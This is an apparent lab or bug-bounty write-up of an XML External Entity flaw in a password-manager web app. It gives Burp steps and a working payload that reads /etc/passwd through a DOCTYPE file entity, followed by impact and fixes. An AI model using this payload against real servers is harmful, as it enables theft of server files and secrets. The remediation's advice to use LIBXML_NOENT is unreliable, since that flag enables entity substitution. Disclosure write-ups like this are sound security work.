---
title: "XML External Entity (XXE) via Vault Item Registration — SecureVault Password Manager"
date: 2026-11-15
slug: "register"
categories: ["XML External Entity"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "XML External Entity (XXE) via Vault Item Registration — SecureVault Password Manager Description Affected URL: https://register.pwnedbox.site/index.php The SecureVault Password Manager application..."
summary: "XML External Entity (XXE) via Vault Item Registration — SecureVault Password Manager Description Affected URL: https://register.pwnedbox.site/index.php The SecureVault Password Manager application..."
ShowToc: true
TocOpen: false
---
XML External Entity (XXE) via Vault Item Registration — SecureVault Password Manager

## Description
**Affected URL:** https://register.pwnedbox.site/index.php

The SecureVault Password Manager application accepts vault item data as
XML (Content-Type: application/xml) when a user saves a new item via
the "Add Vault Item" form. The XML parser processes external entity
declarations without restriction, allowing an attacker to inject a
malicious DOCTYPE and reference local files using the file:// protocol.

The injected entity value is reflected back in every field of the JSON
response, making this a Classic (in-band) XXE vulnerability. All XML
fields in the vault item structure — site, url, username, password,
and category — are vulnerable to entity expansion.

## Steps to Reproduce
1. Log in to SecureVault at https://register.pwnedbox.site/ and click
   "+ Add Item".
2. Fill in any values and click Save. Intercept the outgoing POST
   request to /index.php in Burp Suite.
   Normal request body:
   &lt;?xml version="1.0" encoding="UTF-8"?&gt;
   &lt;vault_item&gt;
     &lt;site&gt;asdf&lt;/site&gt;
     &lt;url&gt;https://asdf.com&lt;/url&gt;
     &lt;username&gt;asdf&lt;/username&gt;
     &lt;password&gt;asdf&lt;/password&gt;
     &lt;category&gt;Websites&lt;/category&gt;
   &lt;/vault_item&gt;
3. Send the intercepted request to Repeater.
4. Replace the body with the following XXE payload:
   &lt;?xml version="1.0" encoding="UTF-8"?&gt;
   &lt;!DOCTYPE foo [ &lt;!ENTITY payload SYSTEM "file:///etc/passwd"&gt; ]&gt;
   &lt;vault_item&gt;
     &lt;site&gt;&payload;&lt;/site&gt;
     &lt;url&gt;&payload;&lt;/url&gt;
     &lt;username&gt;&payload;&lt;/username&gt;
     &lt;password&gt;&payload;&lt;/password&gt;
     &lt;category&gt;&payload;&lt;/category&gt;
   &lt;/vault_item&gt;
5. Send the request. The full contents of /etc/passwd are reflected in
   all five fields of the JSON response.

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)
![](poc3.png)

## Impact
An attacker with a valid session can read arbitrary local files from
the server by injecting external entity references into the XML vault
item body. The full /etc/passwd was retrieved and reflected in all
five response fields simultaneously. This could be used to read
application config files, .env files, or other sensitive server-side
files.

## Remediation
1. Disable external entity processing in the XML parser —
   use LIBXML_NOENT | LIBXML_NONET flags, or call
   libxml_disable_entity_loader(true) in PHP &lt; 8.0.
2. Disable DOCTYPE declarations entirely if not required.
3. Switch the vault item API to accept JSON instead of XML —
   eliminates the XXE attack surface completely.
